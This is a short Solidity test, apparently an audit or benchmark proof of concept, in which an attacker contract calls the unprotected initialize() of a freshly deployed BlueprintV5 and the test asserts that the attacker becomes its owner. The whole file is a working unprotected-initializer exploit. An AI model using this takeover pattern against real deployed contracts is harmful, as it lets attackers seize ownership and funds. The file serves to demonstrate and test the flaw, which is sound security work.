// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../../src/BlueprintV5.sol";

contract InitAttacker_230_L13_r3 {
    constructor(address target) {
        BlueprintV5(target).initialize();
    }
}

contract Exploit_230_L13_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        BlueprintV5 fresh = new BlueprintV5();
        address attacker = address(new InitAttacker_230_L13_r3(address(fresh)));

        assertEq(fresh.owner(), attacker, "attacker did not take ownership");
    }
}
